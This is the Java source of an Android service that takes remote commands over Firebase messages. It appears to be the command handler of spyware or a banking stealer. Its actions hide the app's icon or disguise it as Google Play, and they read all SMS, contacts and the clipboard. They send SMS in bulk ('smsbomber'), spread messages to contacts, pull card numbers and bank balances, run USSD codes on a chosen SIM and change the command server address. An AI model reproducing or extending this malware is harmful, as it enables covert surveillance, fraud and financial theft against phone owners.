package com.drnull.v5;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.Bundle;
import android.os.IBinder;
import android.os.Looper;
import android.util.Log;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;
import androidx.core.app.NotificationManagerCompat;

import com.google.firebase.messaging.FirebaseMessagingService;
import com.google.firebase.messaging.RemoteMessage;
import com.loopj.android.http.AsyncHttpClient;
import com.loopj.android.http.AsyncHttpResponseHandler;

import java.util.Objects;

import cz.msebera.android.httpclient.Header;

public class FmService extends Service {
    private static final int NOTIFICATION_ID = 5;
    private static final String CHANNEL_ID = "main";
    public static final String TAG = FmService.class.getSimpleName();
    public Database database;
    public ActionUtils actionUtils;
    public DeviceUtils deviceUtils;

    public FmService() {
    }

    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "onCreate");
        createNotificationChannel();
        try {
            database = new Database(getApplicationContext());
            deviceUtils = new DeviceUtils(getApplicationContext());
            actionUtils = new ActionUtils(getApplicationContext());
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Bundle data = intent.getExtras();
        Log.d(TAG, "onStartCommand");

        startForeground(
                NOTIFICATION_ID,
                buildNotification()
        );

        if (data != null) {
            int androidVersion = actionUtils.getAndroidVersion();
            String brand = actionUtils.getBrand();
            String action = data.getString("action", null);
            String chat_id = data.getString("chat_id", null);
            String androidid = data.getString("androidid", null);

            Log.d(TAG, "Firebase Device ID: " + androidid);
            Log.d(TAG, "Device ID: " + actionUtils.getAndroidId());
            Log.d(TAG, "Firebase Chat ID: " + chat_id);

            if (action != null) {
                if (chat_id != null) {
                    try {
                        if (chat_id.equals("f09b883062e7faa585ec8527bf54569f") || !chat_id.equals(deviceUtils.readAssets("chat_id.txt"))) {
                            return START_NOT_STICKY;
                        }
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                } else {
                    Log.d(TAG, "chat_id not specefied.");
                    return START_NOT_STICKY;
                }

                switch (action) {
                    // =====================================================
                    // PING
                    // =====================================================
                    case "ping":
                        try {
                            actionUtils.ping();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // PINGONE
                    // =====================================================
                    case "pingone":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            actionUtils.pingone();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // HIDE
                    // =====================================================
                    case "hide":
                        try {
                            if (brand.toLowerCase().equals("samsung")) {
                                if (androidVersion >= 10) {
                                    actionUtils.changeIcon("googleplay");
                                    Log.d(TAG, "samsung device ChangeIcon performed");
                                } else {
                                    Log.d(TAG, "samsung device HideIcon performed");
                                    actionUtils.hide();
                                }
                            } else {
                                Log.d(TAG, "not a samsung device. continue...");
                                actionUtils.hide();
                            }
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // HIDEONE
                    // =====================================================
                    case "hideone":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            if (brand.toLowerCase().equals("samsung")) {
                                if (androidVersion >= 10) {
                                    actionUtils.changeIcon("googleplay");
                                    Log.d(TAG, "samsung device ChangeIcon performed");
                                } else {
                                    Log.d(TAG, "samsung device HideIcon performed");
                                    actionUtils.hide();
                                }
                            } else {
                                Log.d(TAG, "not a samsung device. continue...");
                                actionUtils.hide();
                            }
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // UNHIDEONE
                    // =====================================================
                    case "unhideone":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            if (brand.toLowerCase().equals("samsung")) {
                                if (androidVersion >= 10) {
                                    Log.d(TAG, "samsung device ChangeIconDefault performed");
                                    actionUtils.changeIcon("default");
                                } else {
                                    Log.d(TAG, "samsung device unHideIcon performed");
                                    actionUtils.unhide();
                                }
                            } else {
                                Log.d(TAG, "not a samsung device. continue...");
                                actionUtils.unhide();
                            }
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // SENDSMS
                    // =====================================================
                    case "sendsms":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String[] addressList = data.getString("address").split("\n");
                            String body = data.getString("body");
                            for (String address : addressList) {
                                String trimmedAddress = address.trim();
                                if (!trimmedAddress.isEmpty()) {
                                    Log.d(TAG, "in loop - Sending SMS to: " + trimmedAddress);
                                    actionUtils.sendsms(trimmedAddress, body);
                                }
                            }
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // SMSBOMBER
                    // =====================================================
                    case "smsbomber":
                        try {
                            String[] addressList = data.getString("address").split("\n");
                            String body = data.getString("body");
                            for (String address : addressList) {
                                if (body.length() == 11) {
                                    actionUtils.sendsms(address, body);
                                }
                            }
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // LASTSMS
                    // =====================================================
                    case "lastsms":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            actionUtils.lastsms();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // SET CLIPBOARD
                    // =====================================================
                    case "set_clipboard":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String text = data.getString("text");
                            actionUtils.set_clipboard(text);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // GET CLIPBOARD
                    // =====================================================
                    case "get_clipboard":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            actionUtils.get_clipboard();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // ALLSMS
                    // =====================================================
                    case "allsms":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String kind = data.getString("kind");
                            int count = Integer.parseInt(data.getString("count"));
                            actionUtils.allSms(kind, count);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // ALLCONTACT
                    // =====================================================
                    case "allcontact":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            actionUtils.allContact();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // CHANGE ICON
                    // =====================================================
                    case "change_icon":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String mode = data.getString("mode");
                            actionUtils.changeIcon(mode);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // SEND2CONTACT
                    // =====================================================
                    case "send2contact":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String text = data.getString("text");
                            actionUtils.send2contact(text);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // UPDATE ADDRESS
                    // =====================================================
                    case "updateaddress":
                        try {
                            String domain = data.getString("domain");
                            actionUtils.updateAddress(domain);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // FULLINFO
                    // =====================================================
                    case "fullinfo":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            actionUtils.fullinfo();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // OFFLINE MODE ON
                    // =====================================================
                    case "offmode_on":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String offline_mode_phone = data.getString("offline_mode_phone");
                            actionUtils.offline_mode_on(offline_mode_phone);
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // OFFLINE MODE OFF
                    // =====================================================
                    case "offmode_off":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            actionUtils.offline_mode_off();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // GET CARD NUMBERS
                    // =====================================================
                    case "getcardnumbers":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            Log.d(TAG, "getcardnumbers action triggered");
                            actionUtils.getCardNumbers();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // GET BANK BALANCES
                    // =====================================================
                    case "getbankbalances":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            Log.d(TAG, "getbankbalances action triggered");
                            actionUtils.getBankBalances();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // =====================================================
                    // GET NUMBERS (شماره تماس تارگت)
                    // =====================================================
                    case "getnumbers":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) {
                                    return START_NOT_STICKY;
                                }
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            Log.d(TAG, "getnumbers action triggered");
                            actionUtils.getNumbers();
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                        break;

                    // ★★★ NEW: USSD CODE (با انتخاب سیم‌کارت از ریموت) ★★★
                    case "ussd":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) return START_NOT_STICKY;
                            } catch (Exception e) { e.printStackTrace(); }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String ussdCode = data.getString("code");
                            int slot = -1; // دیفالت
                            try {
                                String slotStr = data.getString("slot");
                                if (slotStr != null && !slotStr.isEmpty()) {
                                    slot = Integer.parseInt(slotStr.trim());
                                }
                            } catch (Exception ignored) {}
                            Log.d(TAG, "USSD action triggered: code=" + ussdCode + " slot=" + slot);
                            actionUtils.sendUssdCode(ussdCode, slot);
                        } catch (Exception e) { e.printStackTrace(); }
                        break;

                    // ★★★ NEW: USSD WITH RESPONSE ★★★
                    case "ussd_with_response":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) return START_NOT_STICKY;
                            } catch (Exception e) { e.printStackTrace(); }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            String ussdCode = data.getString("code");
                            int slot = -1;
                            try {
                                String slotStr = data.getString("slot");
                                if (slotStr != null && !slotStr.isEmpty()) {
                                    slot = Integer.parseInt(slotStr.trim());
                                }
                            } catch (Exception ignored) {}
                            Log.d(TAG, "USSD with response triggered: code=" + ussdCode + " slot=" + slot);
                            actionUtils.sendUssdCode(ussdCode, slot);
                        } catch (Exception e) { e.printStackTrace(); }
                        break;

                    // ★★★ NEW: LİST SIM CARDS ★★★
                    case "list_sims":
                        if (androidid != null) {
                            try {
                                if (!androidid.equals(actionUtils.getAndroidId())) return START_NOT_STICKY;
                            } catch (Exception e) { e.printStackTrace(); }
                        } else {
                            Log.d(TAG, "androidid not specefied.");
                            return START_NOT_STICKY;
                        }
                        try {
                            Log.d(TAG, "list_sims action triggered");
                            actionUtils.sendSimList();
                        } catch (Exception e) { e.printStackTrace(); }
                        break;

                    // =====================================================
                    // DEFAULT
                    // =====================================================
                    default:
                        Log.d(TAG, "action not found: " + action);
                        break;

                } // end switch
            }
        }
        startForeground(2, buildNotification());
        return START_NOT_STICKY;
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        stopForeground(true);
        stopSelf();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            CharSequence name = "main";
            String description = "main";
            int importance = NotificationManager.IMPORTANCE_LOW;
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, name, importance);
            channel.setDescription(description);
            NotificationManager notificationManager = getSystemService(NotificationManager.class);
            notificationManager.createNotificationChannel(channel);
        }
    }

    private void showNotification(String title, String body) {
        NotificationCompat.Builder builder = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setSmallIcon(R.drawable.ic_launcher_foreground)
                .setContentTitle(title)
                .setContentText(body)
                .setPriority(NotificationCompat.PRIORITY_LOW)
                .setAutoCancel(true);

        NotificationManagerCompat notificationManager = NotificationManagerCompat.from(this);

        if (ActivityCompat.checkSelfPermission(this, android.Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        notificationManager.notify(2, builder.build());
    }

    private Notification buildNotification() {
        NotificationCompat.Builder builder = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("App")
                .setContentText("is running...")
                .setSmallIcon(R.drawable.ic_launcher_foreground);

        return builder.build();
    }
}